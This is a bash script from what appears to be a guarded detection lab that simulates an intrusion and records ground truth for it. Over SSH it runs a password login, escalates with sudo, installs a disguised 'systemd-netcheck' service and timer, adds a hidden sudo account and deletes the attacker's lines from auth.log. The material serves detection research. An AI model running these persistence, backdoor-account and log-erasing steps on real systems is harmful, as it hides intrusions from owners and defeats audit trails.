#!/bin/bash
# Runs in the attacker's network namespace inside the VM. The service is a renamed sleep.
set -eu
. /lab/lib/guard.sh 2>/dev/null || { echo "REFUSED: runs only inside the hosttrace lab" >&2; exit 97; }
truth "login as deploy from $ATTACKER_IP with the right password at the first try"
SSHPASS="$LAB_WEAK_PASSWORD" session "$ATTACKER_IP" -o PubkeyAuthentication=no "deploy@$TARGET_IP" <<CMDS
id
systemctl list-units --type=service --no-pager | head
echo '$LAB_WEAK_PASSWORD' | sudo -S -v
sudo mkdir -p /usr/local/lib/systemd-netcheck
sudo cp /bin/sleep /usr/local/lib/systemd-netcheck/netcheckd
printf '[Unit]\nDescription=Network Connectivity Check\n[Service]\nExecStart=/usr/local/lib/systemd-netcheck/netcheckd 86400\nRestart=always\n[Install]\nWantedBy=multi-user.target\n' | sudo tee /etc/systemd/system/systemd-netcheck.service
printf '[Unit]\nDescription=Network Connectivity Refresh\n[Timer]\nOnBootSec=5min\nOnUnitActiveSec=1h\nUnit=systemd-netcheck.service\n[Install]\nWantedBy=timers.target\n' | sudo tee /etc/systemd/system/systemd-netcheck.timer
sudo systemctl daemon-reload
sudo systemctl enable --now systemd-netcheck.service systemd-netcheck.timer
sleep 3
sudo useradd -m -s /bin/bash -G sudo sysbackup
sudo sed -i '/$ATTACKER_IP/d' /var/log/auth.log
exit
CMDS
truth "service, timer and account added, own lines removed from auth.log"
